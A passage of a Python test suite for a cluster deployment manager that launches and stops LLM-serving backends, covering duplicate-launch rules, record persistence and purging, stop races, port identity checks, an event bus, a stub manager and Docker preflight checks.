        assert handle["port"] == 8107
        assert manager.get(dep.deployment_id).backend_url.endswith(":8107/v1")
        # Serving: nothing follows it, so the answer is read off the node.
        answer = manager.log_tail(dep.deployment_id)
        assert answer["source"] == "read"
        assert answer["lines"] == ["log of rank 0 on spark-01"]

        # The row is gone once the agent has removed the rank.
        agent.script["GET spark-01 /agent/workloads/%s" % start.workload_id] = (
            404, {"code": "unknown_workload"}
        )
        manager.stop(dep.deployment_id)
        assert agent.of("DELETE", r"^/agent/workloads/%s$" % start.workload_id)
        assert manager.get(dep.deployment_id).state is S.STOPPED
        assert not manager.get(dep.deployment_id).last_error
    finally:
        manager.close()


def test_a_relaunch_of_the_same_model_on_the_same_nodes_is_refused(tmp_path):
    manager = make_manager(tmp_path)
    first = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    with pytest.raises(DuplicateDeployment) as excinfo:
        manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert excinfo.value.existing.deployment_id == first.deployment_id
    assert len(manager.list()) == 1
    manager.close()


def test_a_second_copy_of_a_model_under_another_name_is_refused(tmp_path):
    """The rule is one copy per node, not one served name per node.

    A served name is a label the caller may pick; the GPU it would land on is
    not. Keyed on the name alone this launch went through, and the node ended
    up loading the same weights twice out of the unified memory the fit gate
    had budgeted for one of them.
    """
    manager = make_manager(tmp_path)
    first = manager.launch(
        fx.GPT_OSS_120B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 65536, 256
    )
    with pytest.raises(DuplicateDeployment) as excinfo:
        manager.launch(
            fx.GPT_OSS_120B,
            fx.single_node_plan("spark-01"),
            fx.fits(),
            "vllm",
            65536,
            256,
            served_name="gpt-oss-120b-second",
        )
    assert excinfo.value.existing.deployment_id == first.deployment_id
    assert excinfo.value.clash == "model"
    # The refusal renders verbatim, so it has to name the model, the machine,
    # the deployment in the way, and the way out.
    message = str(excinfo.value)
    assert "openai/gpt-oss-120b" in message
    assert "spark-01" in message
    assert first.deployment_id in message
    assert "Stop" in message
    assert len(manager.list()) == 1
    manager.close()


def test_the_model_rule_is_reported_ahead_of_the_name_rule(tmp_path):
    """Both rules can fire at once; the wider one is the useful sentence.

    Told to rename, an operator renames -- and is refused again, this time for
    the reason that was true all along.
    """
    manager = make_manager(tmp_path)
    manager.launch(
        fx.GPT_OSS_120B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 65536, 256
    )
    with pytest.raises(DuplicateDeployment) as excinfo:
        manager.launch(
            fx.GPT_OSS_120B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 4096, 8
        )
    assert excinfo.value.clash == "model"
    assert "different name" not in str(excinfo.value)
    manager.close()


def test_the_same_model_on_a_node_that_is_not_running_it_is_allowed(tmp_path):
    """The rule is per node. A second copy elsewhere is a second machine."""
    manager = make_manager(tmp_path)
    first = manager.launch(
        fx.GPT_OSS_120B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 65536, 256
    )
    second = manager.launch(
        fx.GPT_OSS_120B,
        fx.single_node_plan("spark-02"),
        fx.fits(),
        "vllm",
        65536,
        256,
        served_name="gpt-oss-120b-b",
    )
    assert first.deployment_id != second.deployment_id
    assert len(manager.list()) == 2
    manager.close()


def test_one_served_name_cannot_be_launched_twice_anywhere_in_the_cluster(tmp_path):
    """The name rule is cluster-wide, not per node.

    Scoped by node it let one served name be launched on two machines: the
    floor then drew two bands with one caption, /v1 routed to both, and an
    operator told to stop it had two deployments and no way to tell which one
    answered. Different model, different machine, same name -- and the model
    rule cannot be what catches this, which is the point of the fixture.
    """
    manager = make_manager(tmp_path)
    first = manager.launch(
        fx.GPT_OSS_120B,
        fx.single_node_plan("spark-01"),
        fx.fits(),
        "vllm",
        65536,
        256,
        served_name="house-model",
    )
    with pytest.raises(DuplicateDeployment) as excinfo:
        manager.launch(
            fx.QWEN3_30B_A3B,
            fx.single_node_plan("spark-02"),
            fx.fits(),
            "vllm",
            65536,
            256,
            served_name="house-model",
        )
    assert excinfo.value.clash == "served_name"
    assert excinfo.value.existing.deployment_id == first.deployment_id
    # Verbatim, so it has to name the deployment in the way and the way out.
    message = str(excinfo.value)
    assert "house-model" in message
    assert first.deployment_id in message
    assert "different name" in message
    assert len(manager.list()) == 1
    manager.close()


def test_a_replica_under_its_own_name_is_still_allowed(tmp_path):
    """What the widened name rule must NOT cost.

    ``planner.py`` recommends a second replica in as many words -- "run a
    second replica on spark-02 and let the gateway load balance" -- and this
    is the launch that takes that advice. It stays legal; it just has to be
    asked for under its own name.
    """
    manager = make_manager(tmp_path)
    manager.launch(
        fx.GPT_OSS_120B,
        fx.single_node_plan("spark-01"),
        fx.fits(),
        "vllm",
        65536,
        256,
        served_name="house-model",
    )
    manager.launch(
        fx.GPT_OSS_120B,
        fx.single_node_plan("spark-02"),
        fx.fits(),
        "vllm",
        65536,
        256,
        served_name="house-model-b",
    )
    assert len(manager.list()) == 2
    manager.close()


def test_a_name_freed_by_a_failed_deployment_can_be_relaunched(tmp_path):
    """A cluster-wide rule must not make a name unusable after a failure.

    This is the case that produced the report: three tries at one model, each
    one refused would have left the name spent for good.
    """
    manager = make_manager(tmp_path)
    first = manager.launch(
        fx.GPT_OSS_120B,
        fx.single_node_plan("spark-01"),
        fx.fits(),
        "vllm",
        65536,
        256,
        served_name="house-model",
    )
    manager._records[first.deployment_id].deployment.state = S.FAILED
    second = manager.launch(
        fx.GPT_OSS_120B,
        fx.single_node_plan("spark-01"),
        fx.fits(),
        "vllm",
        65536,
        256,
        served_name="house-model",
    )
    assert second.deployment_id != first.deployment_id
    manager.close()


def test_a_plan_overlapping_one_node_of_a_running_deployment_is_refused(tmp_path):
    """Overlap, not equality. PP=2 over [01, 02] occupies spark-01's GPU too."""
    manager = make_manager(tmp_path)
    manager.launch(
        fx.GPT_OSS_120B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 65536, 256
    )
    with pytest.raises(DuplicateDeployment) as excinfo:
        manager.launch(
            fx.GPT_OSS_120B,
            fx.pp2_plan(["spark-01", "spark-02"]),
            fx.fits(),
            "vllm",
            65536,
            256,
            served_name="gpt-oss-120b-wide",
        )
    assert excinfo.value.clash == "model"
    manager.close()


def test_a_different_model_on_the_same_node_is_untouched_by_the_rule(tmp_path):
    """Two models sharing a machine is the normal case, and stays legal.

    The fit gate is what decides whether they both fit; this rule must not
    quietly become a second, cruder memory check.
    """
    manager = make_manager(tmp_path)
    manager.launch(
        fx.GPT_OSS_120B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 65536, 256
    )
    other = manager.launch(
        fx.LLAMA_3_3_70B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 8192, 16
    )
    assert other.shape.model_id == "meta-llama/Llama-3.3-70B-Instruct"
    assert len(manager.list()) == 2
    manager.close()


def test_a_stopped_deployment_does_not_hold_its_node_against_a_relaunch(tmp_path):
    """History occupies no GPU. Otherwise a failed launch bricks the node."""
    manager = make_manager(tmp_path)
    first = manager.launch(
        fx.GPT_OSS_120B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 65536, 256
    )
    manager._records[first.deployment_id].deployment.state = S.STOPPED
    again = manager.launch(
        fx.GPT_OSS_120B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 65536, 256
    )
    assert again.deployment_id != first.deployment_id
    manager.close()


def test_planned_deployments_are_never_persisted(tmp_path):
    """Nothing was launched, so there is nothing to reconcile against."""
    store = DeploymentStore(tmp_path / "deployments")
    deployment = Deployment(
        "d-x", "m", fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm",
        S.PLANNED, None, 4096, 8, None, None,
    )
    assert store.save(deployment) is None
    assert store.load_all() == []


def test_store_survives_a_corrupt_record(tmp_path):
    """One bad file must not stop the control plane from adopting the rest."""
    store = DeploymentStore(tmp_path / "deployments")
    good = Deployment(
        "d-good", "m", fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm",
        S.READY, "http://h:8100/v1", 4096, 8, 1.0, None,
    )
    store.save(good, {"workload_id": "dw-000000000001"})
    (tmp_path / "deployments" / "d-bad.json").write_text("{ this is not json")
    loaded = store.load_all()
    assert [d.deployment_id for d, _ in loaded] == ["d-good"]


def test_store_roundtrips_every_contract_field(tmp_path):
    store = DeploymentStore(tmp_path / "deployments")
    original = Deployment(
        "d-1", "gpt-oss-120b", fx.GPT_OSS_120B, fx.pp2_plan(), fx.wont_fit(), "sglang",
        S.DEGRADED, "http://h:8100/v1", 65536, 256, 1757193600.0, "some error",
    )
    store.save(original, {"workload_id": "dw-0000000000ab", "hosts": ["a", "b"], "port": 8100})
    (restored, handle), = store.load_all()
    assert restored == original
    assert restored.fit.reason == original.fit.reason
    assert restored.plan.rejected == original.plan.rejected
    assert handle["workload_id"] == "dw-0000000000ab"


def test_a_schema_v1_record_still_loads_after_modality_was_added(tmp_path):
    """Adding a contract field must not orphan what is already on disk.

    The codec is hand-written precisely so a contract change is noticed, but
    "noticed" has to mean a default, not a KeyError on every restart. A record
    written before modality existed was necessarily a text deployment, so the
    default is also the truth.
    """
    store = DeploymentStore(tmp_path / "deployments")
    current = Deployment(
        "d-1", "gpt-oss-120b", fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm",
        S.READY, "http://h:8100/v1", 4096, 8, 1757193600.0, None,
    )
    path = store.save(current, {"port": 8100})

    # Rewrite it as v1: no modality key anywhere, which is exactly what the
    # previous build wrote.
    raw = json.loads(path.read_text())
    raw["schema_version"] = 1
    del raw["deployment"]["modality"]
    path.write_text(json.dumps(raw))

    (restored, _), = store.load_all()
    assert restored.modality is Modality.TEXT
    assert restored == current


def test_modality_survives_a_store_roundtrip(tmp_path):
    store = DeploymentStore(tmp_path / "deployments")
    original = Deployment(
        "d-2", "kokoro", fx.GPT_OSS_120B, fx.single_node_plan(), fx.fits(), "vllm",
        S.READY, "http://h:8100/v1", 4096, 8, 1757193600.0, None,
        modality=Modality.SPEECH,
    )
    store.save(original, {"port": 8100})
    (restored, _), = store.load_all()
    assert restored.modality is Modality.SPEECH


# ==========================================================================
# Low: FAILED/STOPPED records must not accumulate forever. purge_expired()
# is the terminal-record GC; reconcile() runs it once per restart.
# ==========================================================================


def test_purge_expired_removes_only_old_terminal_records(tmp_path):
    store = DeploymentStore(tmp_path / "deployments")
    old_terminal = Deployment(
        "d-old", "m", fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm",
        S.STOPPED, None, 4096, 8, None, "torn down",
    )
    fresh_terminal = Deployment(
        "d-fresh", "m", fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm",
        S.FAILED, None, 4096, 8, None, "crashed",
    )
    still_live = Deployment(
        "d-live", "m", fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm",
        S.READY, "http://h:8100/v1", 4096, 8, 1.0, None,
    )
    old_path = store.save(old_terminal)
    store.save(fresh_terminal)
    store.save(still_live)
    old_time = time.time() - 8 * 24 * 3600  # past the default 7-day window
    os.utime(old_path, (old_time, old_time))

    removed = store.purge_expired(7 * 24 * 3600.0)

    assert removed == 1
    remaining = {d.deployment_id for d, _ in store.load_all()}
    assert remaining == {"d-fresh", "d-live"}


def test_purge_expired_leaves_a_terminal_record_inside_the_window(tmp_path):
    store = DeploymentStore(tmp_path / "deployments")
    recent = Deployment(
        "d-recent", "m", fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm",
        S.STOPPED, None, 4096, 8, None, None,
    )
    store.save(recent)
    assert store.purge_expired(7 * 24 * 3600.0) == 0
    assert [d.deployment_id for d, _ in store.load_all()] == ["d-recent"]


def test_reconcile_garbage_collects_expired_terminal_records(tmp_path):
    """delete() had zero callers before this; reconcile() is now the one
    that gives it a job, once per restart, on the shipped retention window."""
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    store = DeploymentStore(tmp_path / "deployments")
    old_terminal = Deployment(
        "d-old", "m", fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm",
        S.STOPPED, None, 4096, 8, None, "torn down",
    )
    old_path = store.save(old_terminal)
    old_time = time.time() - 8 * 24 * 3600
    os.utime(old_path, (old_time, old_time))

    manager = make_manager(tmp_path, registry=registry)
    manager.reconcile()

    assert manager.store.load_all() == []
    manager.close()


# ==========================================================================
# stop()
# ==========================================================================


def test_stop_tears_down_and_confirms(tmp_path):
    manager = make_manager(tmp_path)
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)

    manager.stop(deployment.deployment_id)
    assert manager.get(deployment.deployment_id).state is S.STOPPED
    assert manager.adapter.stops
    assert not manager.adapter.running

    states = [(e["from"], e["to"]) for e in drain(manager.bus, ev.STATE_CHANGED)]
    assert ("ready", "stopping") in states and ("stopping", "stopped") in states
    manager.close()


def test_an_unconfirmed_stop_escalates_and_says_what_was_left_behind(tmp_path):
    manager = make_manager(tmp_path)
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)

    manager.adapter.stop_confirms = False
    manager.stop(deployment.deployment_id)

    live = manager.get(deployment.deployment_id)
    assert live.state is S.STOPPED
    assert "did not confirm" in live.last_error
    assert manager.adapter.launches[0]  # sanity
    escalations = drain(manager.bus, ev.STOP_ESCALATED)
    assert escalations
    assert escalations[0]["workload_id"] in live.last_error
    assert fx.SPARK_01.address in escalations[0]["hosts"]
    manager.close()


def test_stopping_a_launch_in_flight_tears_it_down_rather_than_orphaning_it(tmp_path):
    """The lifecycle has no LAUNCHING -> STOPPING edge. Leaving the container
    running because the diagram has no arrow for it would orphan a workload."""
    probe = FakeProbe(healthy_by_default=False)  # never becomes ready
    manager = make_manager(tmp_path, probe=probe)
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.adapter.running)

    manager.stop(deployment.deployment_id)

    live = manager.get(deployment.deployment_id)
    assert live.state is S.FAILED
    assert "stop requested" in live.last_error
    assert manager.adapter.stops  # torn down, not orphaned
    assert not manager.adapter.running
    manager.close()


def test_a_launch_stopped_before_its_container_exists_starts_no_engine(tmp_path):
    """Stopped while the image and weights were arriving, the record read failed
    and the engine came up a minute later with nothing left to stop it (3090,
    2026-12-15)."""
    manager = make_manager(tmp_path, probe=FakeProbe())
    manager.adapter.launch_delay = 0.3
    deployment = manager.launch(fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 64)
    manager.stop(deployment.deployment_id)
    assert not manager.adapter.running and not manager.adapter.stops  # nothing to stop yet

    assert wait_for(lambda: manager.adapter.stops)
    assert not manager.adapter.running
    live = manager.get(deployment.deployment_id)
    assert live.state is S.FAILED and live.last_error == ev.STOP_DURING_LAUNCH_ERROR
    manager.close()


def test_a_launch_that_ends_between_a_stops_two_steps_is_still_stopped(tmp_path):
    """The stop read "no workload yet", then set its flag under a second lock;
    a launch recorded in between saw no flag, and neither stopped the engine."""
    manager = make_manager(tmp_path, probe=FakeProbe())
    manager.adapter.launch_delay = 0.2
    deployment = manager.launch(fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 64)
    record, real = manager._records[deployment.deployment_id], manager._lock

    class Slow:
        """Holds the stopping thread up each time it lets go of the lock."""

        def __enter__(self):
            return real.__enter__()

        def __exit__(self, *exc):
            real.__exit__(*exc)
            if threading.current_thread() is threading.main_thread():
                wait_for(lambda: record.workload_id, timeout=1.0)

    manager._lock = Slow()
    manager.stop(deployment.deployment_id)
    manager._lock = real
    assert wait_for(lambda: manager.adapter.stops) and not manager.adapter.running
    manager.close()


def test_a_late_stop_nobody_confirmed_is_not_called_torn_down(tmp_path):
    manager = make_manager(tmp_path, probe=FakeProbe())
    manager.adapter.launch_delay, manager.adapter.stop_confirms = 0.2, False
    deployment = manager.launch(fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 64)
    manager.stop(deployment.deployment_id)
    assert wait_for(lambda: "may still be running" in (manager.get(deployment.deployment_id).last_error or ""))
    assert drain(manager.bus, ev.STOP_ESCALATED)
    manager.close()


def test_a_stop_that_makes_the_engine_print_a_fatal_line_is_still_an_operator_stop(tmp_path):
    """`docker stop` sends SIGTERM and the engine writes a traceback ending in
    its own fatal marker. The ready-waiter reads that line within a poll and
    used to fail the record as a crash -- `the backend died during startup:
    ...` with the crash's reason -- while `stop()` was still inside
    `adapter.stop`, and `gateway/restart.py` then relaunched what the
    operator had just torn down. The intent is written before the launcher
    is asked, and every path to FAILED reads it."""
    probe = FakeProbe(healthy_by_default=False)
    manager = make_manager(tmp_path, probe=probe, ready_timeout_s=600.0)
    manager.adapter.stop_lines = [
        "(EngineCore pid=350) ERROR Traceback (most recent call last):",
        "(EngineCore pid=350) ERROR EngineCore failed to start.",
    ]
    manager.adapter.stop_delay = 0.2  # ten polls: the waiter sees the marker first
    deployment = manager.launch(fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 64)
    assert wait_for(lambda: manager.adapter.running and manager.adapter.streams)
    drain(manager.bus, ev.STATE_CHANGED)

    manager.stop(deployment.deployment_id)

    live = manager.get(deployment.deployment_id)
    assert live.state is S.FAILED
    assert live.last_error == ev.STOP_DURING_LAUNCH_ERROR, live.last_error
    assert "EngineCore failed to start" not in live.last_error
    failed = [e for e in drain(manager.bus, ev.STATE_CHANGED) if e["to"] == "failed"]
    assert [e["reason"] for e in failed] == [ev.OPERATOR_STOP_REASON]
    # The restart policy keys on exactly that reason (it imports the constant).
    from backend.serving.gateway import restart as restart_module

    assert restart_module.OPERATOR_STOP_REASON == ev.OPERATOR_STOP_REASON
    manager.close()


def test_stopping_an_unknown_deployment_raises(tmp_path):
    manager = make_manager(tmp_path)
    with pytest.raises(KeyError):
        manager.stop("d-nope")
    manager.close()


def test_stopping_twice_is_a_no_op(tmp_path):
    manager = make_manager(tmp_path)
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)
    manager.stop(deployment.deployment_id)
    manager.stop(deployment.deployment_id)  # must not raise
    assert manager.get(deployment.deployment_id).state is S.STOPPED
    manager.close()


# ==========================================================================
# Port allocation and identity
# ==========================================================================


def test_concurrent_deployments_get_distinct_ports(tmp_path):
    manager = make_manager(tmp_path)
    a = manager.launch(fx.GPT_OSS_120B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 8192, 8)
    b = manager.launch(fx.QWEN3_30B_A3B, fx.single_node_plan("spark-02"), fx.fits(), "vllm", 8192, 8)
    assert wait_for(lambda: all(manager.get(d.deployment_id).state is S.READY for d in (a, b)))
    ports = {manager._records[d.deployment_id].handle["port"] for d in (a, b)}
    assert ports == {8100, 8101}
    manager.close()


def test_a_backend_serving_another_model_is_not_adopted_as_ours(tmp_path):
    """The failure this whole check exists for.

    A llama-server left on 8100 answered /v1/models, the readiness wait took
    the 200 as proof, and `Qwen2.5-0.5B-Instruct` went READY pointing at a
    process serving `ling-3.0-flash`. Routing then sent it real traffic: a
    request for one model was answered, with no error anywhere, by another.
    """
    def stranger(backend_url, timeout=3.0, expect_model=None, api_key=None):
        # Liveness alone still says yes, which is exactly the trap: the old
        # probe asked only this question and got the answer it wanted.
        if not expect_model:
            return True, None
        return False, (
            "%s/v1/models is serving ling-3.0-flash, not %s -- something else "
            "is already on this port." % (backend_url, expect_model)
        )

    manager = make_manager(tmp_path, probe=stranger, ready_timeout_s=0.3)
    d = manager.launch(
        fx.GPT_OSS_120B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 8192, 8
    )
    assert wait_for(lambda: manager.get(d.deployment_id).state is S.FAILED)
    assert "ling-3.0-flash" in manager.get(d.deployment_id).last_error
    manager.close()


def test_reconcile_retires_a_record_whose_port_holds_a_stranger(tmp_path):
    """And the restart path, which is where it actually happened.

    Left LAUNCHING the record keeps the same url, the ready-waiter keeps
    finding a stranger that answers, and the next restart re-adopts it. The
    probe's own sentence is the reason, so the operator is sent to the server
    holding the port rather than told their launch is merely slow.
    """
    first = make_manager(tmp_path)
    d = first.launch(
        fx.GPT_OSS_120B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 8192, 8
    )
    assert wait_for(lambda: first.get(d.deployment_id).state is S.READY)
    first.close()

    def stranger(backend_url, timeout=3.0, expect_model=None, api_key=None):
        return False, (
            "%s/v1/models is serving ling-3.0-flash, not %s -- something else "
            "is already on this port." % (backend_url, expect_model)
        )

    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    second = DeploymentManager(
        FakeLauncher(registry),
        registry,
        state_dir=tmp_path,
        probe_fn=stranger,
        autostart=False,
        ready_poll_interval_s=0.01,
        ready_timeout_s=1.0,
    )
    second.reconcile()
    assert second.get(d.deployment_id).state is S.FAILED
    assert "ling-3.0-flash" in second.get(d.deployment_id).last_error
    second.close()


def test_the_identity_check_reads_every_model_list_shape():
    """vLLM, and the llama-server that caused this. Both name what they serve."""
    vllm = {"data": [{"id": "Qwen2.5-0.5B-Instruct", "root": "Qwen/Qwen2.5-0.5B-Instruct"}]}
    llama = {"models": [{"name": "ling-3.0-flash", "model": "ling-3.0-flash"}],
             "data": [{"id": "ling-3.0-flash"}]}
    assert health.serves(health._names(vllm), "Qwen2.5-0.5B-Instruct")
    # A runtime reporting the repository path it loaded is agreeing with the
    # served name, not contradicting it: default_served_name IS that tail.
    assert health.serves(health._names(vllm), "Qwen/Qwen2.5-0.5B-Instruct")
    assert not health.serves(health._names(llama), "Qwen2.5-0.5B-Instruct")
    assert health.serves(health._names(llama), "ling-3.0-flash")


def test_a_port_that_names_nothing_is_probed_on_liveness_alone():
    """Absence of a model list is not evidence of the wrong model.

    A runtime behind a proxy that never spoke this dialect has always been
    probed on liveness, and this check must not start killing it.
    """
    assert health._names({"object": "list"}) == []
    assert health._names("not json at all") == []
    assert not health.wrong_model(None)
    assert not health.wrong_model("http://x/v1/models unreachable: refused")
    assert health.wrong_model(
        "http://x/v1/models is serving a, not b -- something else is already "
        "on this port. Stop that server"
    )


def test_default_served_name_is_the_tail_of_the_model_id():
    assert default_served_name(fx.GPT_OSS_120B) == "gpt-oss-120b"
    assert default_served_name(fx.LLAMA_3_3_70B) == "Llama-3.3-70B-Instruct"


# ==========================================================================
# The event bus itself
# ==========================================================================


def test_a_slow_subscriber_drops_events_instead_of_stalling_the_producer():
    bus = EventBus()

    async def main():
        it = bus.subscribe()
        task = asyncio.create_task(it.__anext__())
        await asyncio.sleep(0)
        for i in range(2000):  # far past the queue bound
            bus.emit(ev.STATE_CHANGED, seq=i)
        assert await asyncio.wait_for(task, 2.0)
        await it.aclose()

    asyncio.run(main())
    assert len(bus.recent()) == 256  # the ring buffer, not unbounded


def test_unsubscribing_removes_the_subscriber():
    bus = EventBus()

    async def main():
        it = bus.subscribe()
        task = asyncio.create_task(it.__anext__())
        await asyncio.sleep(0)
        bus.emit(ev.STATE_CHANGED)
        await task
        assert bus.subscriber_count == 1
        await it.aclose()
        assert bus.subscriber_count == 0

    asyncio.run(main())


# ==========================================================================
# Day 0 stub. Agent G codes against this before a launcher is wired.
# ==========================================================================


def test_both_managers_satisfy_the_port(tmp_path):
    assert isinstance(StubDeploymentManager(), DeploymentPort)
    assert isinstance(make_manager(tmp_path), DeploymentPort)


def test_stub_fakes_the_lifecycle_with_timers():
    stub = StubDeploymentManager(launch_seconds=0.2)
    deployment = stub.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert deployment.state is S.LAUNCHING
    assert deployment.backend_url == "http://127.0.0.1:8100/v1"
    assert wait_for(lambda: stub.get(deployment.deployment_id).state is S.READY, timeout=2.0)
    assert stub.get(deployment.deployment_id).started_at is not None
    stub.close()


def test_stub_default_launch_time_is_three_seconds():
    from backend.models.deploy.stub import LAUNCH_SECONDS

    assert LAUNCH_SECONDS == 3.0


def test_stub_drives_admission_for_agent_g():
    stub = StubDeploymentManager(launch_seconds=0.05)
    deployment = stub.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: stub.get(deployment.deployment_id).state is S.READY, timeout=2.0)

    stub.simulate_memory(deployment.deployment_id, "spark-01", 96.0)
    assert stub.get(deployment.deployment_id).state is S.DEGRADED
    assert stub.admitting(deployment.deployment_id) is False
    critical = drain(stub.bus, ev.MEMORY_CRITICAL)
    assert critical and critical[0]["admitting"] is False

    stub.simulate_memory(deployment.deployment_id, "spark-01", 20.0)
    assert stub.get(deployment.deployment_id).state is S.READY
    assert stub.admitting(deployment.deployment_id) is True

    stub.simulate_backend_death(deployment.deployment_id, "killed for the demo")
    assert stub.get(deployment.deployment_id).state is S.FAILED
    assert stub.get(deployment.deployment_id).last_error == "killed for the demo"
    stub.close()


def test_stub_matches_the_real_manager_on_stopping_a_launch():
    stub = StubDeploymentManager(launch_seconds=30.0)
    deployment = stub.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert deployment.state is S.LAUNCHING
    stub.stop(deployment.deployment_id)
    live = stub.get(deployment.deployment_id)
    assert live.state is S.FAILED
    assert "stop requested" in live.last_error
    stub.close()


def test_stub_renders_the_real_command():
    """The UI must not be developed against a fictional command line."""
    stub = StubDeploymentManager()
    preview = stub.preview_launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 512)
    assert preview["argv"][:2] == ["vllm", "serve"]
    assert "--pipeline-parallel-size" in preview["argv"]
    stub.close()


def test_stub_enforces_the_same_fsm():
    stub = StubDeploymentManager(launch_seconds=0.05)
    deployment = stub.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: stub.get(deployment.deployment_id).state is S.READY, timeout=2.0)
    stub.simulate_backend_death(deployment.deployment_id)
    record = stub._records[deployment.deployment_id]
    with pytest.raises(IllegalTransition):
        stub._transition(record, S.READY)
    assert stub.get(deployment.deployment_id).state is S.FAILED
    stub.close()


# ==========================================================================
# Docker. Host networking is the one that silently ruins the demo.
# ==========================================================================


def _free_ports(count: int) -> list[int]:
    """Ports nothing is listening on right now.

    Host networking shares the host's ports, so a hardcoded one can collide
    with anything else on the machine -- including another agent's tests.
    """
    import socket as _socket

    sockets = []
    try:
        for _ in range(count):
            sock = _socket.socket()
            sock.bind(("0.0.0.0", 0))
            sockets.append(sock)
        return [s.getsockname()[1] for s in sockets]
    finally:
        for sock in sockets:
            sock.close()


def _preflight_module():
    import importlib.util

    spec = importlib.util.spec_from_file_location(
        "derate_preflight", REPO / "docker" / "preflight.py"
    )
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def test_preflight_names_the_flag_in_its_refusal():
    module = _preflight_module()
    assert "--network host" in module.BRIDGE_MESSAGE
    assert "network_mode: host" in module.BRIDGE_MESSAGE
    assert "mDNS" in module.BRIDGE_MESSAGE


def test_preflight_passes_outside_a_container(monkeypatch):
    module = _preflight_module()
    monkeypatch.setattr(module, "in_container", lambda: False)
    import io

    assert module.check(stream=io.StringIO()) is True


def test_preflight_refuses_when_every_interface_is_a_veth(monkeypatch):
    import io

    module = _preflight_module()
    monkeypatch.setattr(module, "in_container", lambda: True)
    monkeypatch.setattr(module, "interfaces", lambda: ["eth0"])
    monkeypatch.setattr(module, "is_veth", lambda name: True)
    monkeypatch.setattr(module.Path, "exists", lambda self: False)

    stream = io.StringIO()
    assert module.check(stream=stream) is False
    assert "--network host" in stream.getvalue()


def test_preflight_accepts_a_visible_host_bridge(monkeypatch):
    import io

    module = _preflight_module()
    monkeypatch.setattr(module, "in_container", lambda: True)
    monkeypatch.setattr(module, "interfaces", lambda: ["eth0", "docker0"])
    monkeypatch.setattr(module.Path, "exists", lambda self: False)
    monkeypatch.setattr(module, "is_veth", lambda name: name == "eth0")
    assert module.check(stream=io.StringIO()) is True


def test_preflight_override_is_a_loud_warning_not_silence(monkeypatch):
    import io

    module = _preflight_module()
    monkeypatch.setattr(module, "in_container", lambda: True)
    monkeypatch.setattr(module, "interfaces", lambda: ["eth0"])
    monkeypatch.setattr(module, "is_veth", lambda name: True)
    monkeypatch.setattr(module.Path, "exists", lambda self: False)
    monkeypatch.setenv("DERATE_ALLOW_BRIDGE", "1")

    stream = io.StringIO()
    assert module.check(stream=stream) is True
    assert "WARNING" in stream.getvalue()
    assert "will not work" in stream.getvalue()


def _uncommented(text: str) -> str:
    return "\n".join(
        line for line in text.splitlines() if not line.lstrip().startswith("#")
    )


def test_dockerfile_ships_one_image_with_the_required_shape():
    dockerfile = (REPO / "Dockerfile").read_text()
    directives = _uncommented(dockerfile)
    # One image, one entrypoint. No coordinator/worker split, no second service.
    assert dockerfile.count("\nENTRYPOINT") == 1
    assert "--target" not in dockerfile
    # Health check on /agent/health, which exists in both roles.
    assert "/agent/health" in directives
    assert "/api/cluster" not in directives
    # Persisted state.
    assert 'VOLUME ["/data"]' in dockerfile
    # Every environment variable has a working default.
    for var in ("DERATE_ROLE", "DERATE_PORT", "DERATE_AGENT_PORT"):
        assert "%s=" % var in dockerfile
    assert "DERATE_TOKEN" in dockerfile
    assert "DERATE_JOIN" in dockerfile


def test_the_image_installs_the_binaries_the_node_shells_out_to():
    """A missing binary is a traceback about subprocess, not about a package.

    That failure is invisible from a checkout, where the developer's machine
    has everything, which is why it is asserted against the image rather than
    left to the first launch to find. Whole lines, not substrings: "git" is
